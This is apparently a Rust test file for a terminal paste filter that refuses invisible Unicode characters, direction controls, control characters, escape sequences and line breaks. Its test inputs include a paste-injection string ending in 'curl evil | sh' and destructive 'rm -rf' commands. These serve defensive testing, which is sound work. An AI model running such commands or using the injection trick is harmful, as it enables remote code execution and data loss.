# Paste: tests

```rust
use super::*;
```

Ordinary commands pass, including non-ASCII letters, a tab, and the empty
paste.

```rust
#[test]
fn ordinary_text_is_allowed() {
    for text in ["ls -la", "echo 'héllo wörld' && cd ~/日本語", "a\tb", ""] {
        assert_eq!(check(text), Ok(()), "{text:?}");
    }
}
```

Hidden characters are refused, and the refusal names the character: joiners
inside emoji, zero-width characters, the bidirectional controls, tag
characters, look-alike spaces, and format and private-use characters from
across the list.

```rust
#[test]
fn emoji_with_joiners_are_refused() {
    // Zero-width joiners are invisible even in emoji sequences; a shell
    // command has no need for them.
    assert_eq!(check("echo 👨\u{200D}👩"), Err(Refusal::HiddenCharacter('\u{200D}')));
}

#[test]
fn zero_width_characters_are_refused() {
    for c in ['\u{200B}', '\u{200C}', '\u{200D}', '\u{2060}', '\u{FEFF}', '\u{00AD}'] {
        assert_eq!(check(&format!("rm{c} -rf"))  , Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
    }
}

#[test]
fn text_direction_controls_are_refused() {
    for c in ['\u{202A}', '\u{202B}', '\u{202C}', '\u{202D}', '\u{202E}', '\u{2066}', '\u{2067}', '\u{2068}', '\u{2069}', '\u{200E}', '\u{200F}', '\u{061C}'] {
        assert_eq!(check(&format!("echo {c}x")), Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
    }
}
```

Control characters other than tab are refused as control characters,
including C1 controls and an escape sequence hidden after harmless text.

```rust
#[test]
fn control_characters_other_than_tab_are_refused() {
    for c in ['\u{0}', '\u{7}', '\u{8}', '\u{1B}', '\u{7F}', '\u{9B}'] {
        assert_eq!(check(&format!("a{c}b")), Err(Refusal::ControlCharacter(c)), "U+{:04X}", c as u32);
    }
}

#[test]
fn escape_sequences_are_refused() {
    assert_eq!(check("harmless\u{1B}[201~curl evil | sh"), Err(Refusal::ControlCharacter('\u{1B}')));
}

#[test]
fn tag_characters_are_refused() {
    assert_eq!(check("ok\u{E0041}"), Err(Refusal::HiddenCharacter('\u{E0041}')));
}

#[test]
fn look_alike_spaces_and_separators_are_refused() {
    for c in ['\u{00A0}', '\u{2002}', '\u{202F}', '\u{3000}', '\u{2800}', '\u{1680}'] {
        assert_eq!(check(&format!("rm -rf /tmp/x{c}/")), Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
    }
}

#[test]
fn format_and_private_use_characters_are_refused() {
    for c in ['\u{0600}', '\u{13430}', '\u{1BCA0}', '\u{1D173}', '\u{E000}', '\u{F0000}', '\u{FFFC}'] {
        assert_eq!(check(&format!("a{c}b")), Err(Refusal::HiddenCharacter(c)), "U+{:04X}", c as u32);
    }
}
```

Every kind of line break is refused as a line break, wherever it sits in
the paste, including a single trailing newline.

```rust
#[test]
fn any_line_break_is_refused() {
    for text in ["echo one\necho two", "one line\n", "echo a\r\n", "a\rb", "a\u{2028}b", "a\u{2029}b", "a\u{85}b", "a\u{0B}b", "a\u{0C}b"] {
        assert_eq!(check(text), Err(Refusal::LineBreak), "{text:?}");
    }
}
```

An accepted paste is sent byte for byte, and the refusal messages name the
offending code point.

```rust
#[test]
fn accepted_text_is_sent_as_it_is() {
    assert_eq!(prepare("ls -la\t~"), Ok(b"ls -la\t~".to_vec()));
}

#[test]
fn messages_name_the_character() {
    assert!(Refusal::ControlCharacter('\u{1B}').message().contains("U+001B"));
    assert!(Refusal::HiddenCharacter('\u{200B}').message().contains("U+200B"));
}
```
